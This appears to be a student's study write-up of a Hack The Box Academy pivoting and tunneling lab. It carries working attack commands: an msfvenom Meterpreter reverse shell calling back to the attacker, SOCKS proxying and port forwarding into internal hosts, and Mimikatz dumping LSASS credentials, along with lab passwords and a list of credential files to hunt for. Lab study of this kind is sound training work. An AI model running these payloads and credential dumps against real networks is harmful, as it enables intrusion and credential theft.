---
tags:
  - cpts
  - penetration-testing
  - pivoting-tunneling-port-forwarding

date: "2023-10-17"
status: complete
difficulty: intermediate
---

# HTB Academy Skills Assessment - Pivoting, Tunneling & Port Forwarding

> **🎯 Objective:** Master the techniques of pivoting, tunneling, and port forwarding in penetration testing.

---

## 📋 Overview

This assessment covers initial access, internal network enumeration, pivoting to other hosts, and accessing sensitive resources like domain controllers. Key concepts include:

- Initial Access
- Network Enumeration
- Pivoting Techniques (SOCKS Proxy & Port Forwarding)
- Credential Harvesting
- Lateral Movement

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
cd /home/
ls
```

### Service-Specific Enumeration
```bash
ssh -i id_rsa webadmin@TARGET_IP
ip a
for i in {1..254};do (ping -c 1 172.16.5.$i | grep "bytes from" &); done
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak SSH Key Management | Compromised credentials lead to further access | High |
| Unrestricted Network Shares | Sensitive data accessible via network shares | Medium |
| Insecure RDP Configuration | Easy lateral movement and privilege escalation | Critical |

### Misconfiguration Checklist
- [ ] Weak SSH keys exposed in user directories
- [ ] Unsecured network shares on critical systems
- [ ] Insecure RDP configurations without NLA

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Pivoting via SOCKS Proxy
```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=YOUR_IP LPORT=9001 -f elf -o payload.elf
scp -i id_rsa payload.elf webadmin@TARGET_IP:~/
msfconsole -q
use exploit/multi/handler
set LHOST 0.0.0.0
set LPORT 9001
set PAYLOAD linux/x64/meterpreter/reverse_tcp
run
ssh -i id_rsa webadmin@TARGET_IP
chmod +x payload.elf
./payload.elf
use auxiliary/server/socks_proxy
set SRVPORT 9050
set SRVHOST 0.0.0.0
set VERSION 4a
run
sessions -i 1
run autoroute -s 172.16.5.0/16
proxychains nmap 172.16.5.35 -Pn -sT
```

### Attack Vector 2: Pivoting via Port Forwarding
```bash
sessions -i 1
run autoroute -s 172.16.5.0/16
portfwd add -l 13389 -p 3389 -r 172.16.5.35
bg
xfreerdp /v:127.0.0.1:13389 /u:mlefay /p:'Plain Human work!'
```

### Attack Vector 3: Credential Harvesting with Mimikatz
```bash
wget https://github.com/gentilkiwi/mimikatz/releases/download/2.2.0-20220919/mimikatz_trunk.zip
unzip mimikatz_trunk.zip
cd x64/
mimikatz.exe sekurlsa::minidump C:\Users\mlefay\AppData\Local\Temp\lsass.DMP
mimikatz.exe sekurlsa::LogonPasswords
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sessions -i 1
run autoroute -s 172.16.5.0/16
portfwd add -l 23389 -p 3389 -r 172.16.6.25
bg
xfreerdp /v:127.0.0.1:23389 /u:vfrank /p:'Imply wet Unmasked!'
```

### Persistence & Lateral Movement
```bash
sessions -i 1
run autoroute -s 172.16.5.0/16
portfwd add -l 33389 -p 3389 -r DC_IP
bg
xfreerdp /v:127.0.0.1:33389 /u:vfrank /p:'Imply wet Unmasked!'
```

---

## 🗺️ Exam Mental Model

```text
Initial Access -> SSH Key Discovery -> Network Enumeration -> Meterpreter Payload -> Pivoting Setup (SOCKS/Port Forward) -> RDP Access -> LSASS Dump Analysis -> Network Share Access -> Domain Controller Flag Retrieval
```

> [!SUCCESS] Rule of Thumb for Pivoting Techniques
> Always prioritize port forwarding over SOCKS proxy due to reliability and simplicity.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Weak SSH Keys | Monitor SSH login attempts | Rotate keys regularly, use key-based authentication only |
| Unsecured RDP | Network monitoring for unusual RDP activity | Implement NLA, restrict access to specific IPs |
| Insecure Network Shares | File integrity monitoring on DCs | Restrict network share permissions, enable auditing |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Always match SOCKS version in MSF and proxychains configuration.
> 2. Port forwarding is more reliable than SOCKS for pivoting to single services.
> 3. Use Mimikatz for credential harvesting from LSASS memory dumps.

---

## 🔗 Related Topics

- [[Initial Access Techniques]]
- [[Network Enumeration Methods]]
- [[Credential Harvesting Tools]]

---

## 🧪 Practice

- [ ] HTB Room: Pivoting, Tunneling & Port Forwarding
- [ ] CTF Challenge: Network Pivot Challenge
- [ ] Reproduce exploit manually without tools